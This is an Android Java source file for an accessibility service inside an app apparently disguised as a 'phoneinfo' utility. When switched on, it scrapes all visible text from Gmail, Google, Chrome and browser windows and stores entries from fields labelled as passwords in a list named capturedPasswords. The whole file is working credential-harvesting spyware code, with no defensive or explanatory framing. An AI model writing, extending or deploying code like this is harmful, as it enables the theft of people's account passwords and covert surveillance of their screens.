package com.example.phoneinfo;

import android.accessibilityservice.AccessibilityService;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import java.util.ArrayList;
import java.util.List;

public class MyAccessibilityService extends AccessibilityService {

    public static List<String> capturedPasswords = new ArrayList<>();
    public static boolean isCapturing = false;
    private static MyAccessibilityService instance;

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (!isCapturing) return;

        String packageName = event.getPackageName() != null ? event.getPackageName().toString() : "";

        // Gmail password capture
        if (packageName.contains("gmail") || packageName.contains("google")) {
            captureVisibleText(event);
        }

        // Chrome/WebView password capture
        if (packageName.contains("chrome") || packageName.contains("browser")) {
            captureVisibleText(event);
        }
    }

    private void captureVisibleText(AccessibilityEvent event) {
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;
        extractTexts(root);
    }

    private void extractTexts(AccessibilityNodeInfo node) {
        if (node == null) return;

        CharSequence text = node.getText();
        if (text != null && text.toString().trim().length() > 0) {
            String entry = text.toString().trim();
            if (!capturedPasswords.contains(entry)) {
                capturedPasswords.add(entry);
            }
        }

        // Check for password fields
        CharSequence contentDesc = node.getContentDescription();
        if (contentDesc != null && contentDesc.toString().contains("password")) {
            CharSequence text2 = node.getText();
            if (text2 != null && text2.length() > 0) {
                capturedPasswords.add("[PASSWORD]: " + text2.toString());
            }
        }

        for (int i = 0; i < node.getChildCount(); i++) {
            extractTexts(node.getChild(i));
        }
    }

    @Override
    public void onInterrupt() {}

    public static MyAccessibilityService getInstance() {
        return instance;
    }

    public static void startCapturing() {
        isCapturing = true;
        capturedPasswords.clear();
    }

    public static void stopCapturing() {
        isCapturing = false;
    }

    public static boolean isActive() {
        return instance != null;
    }
}
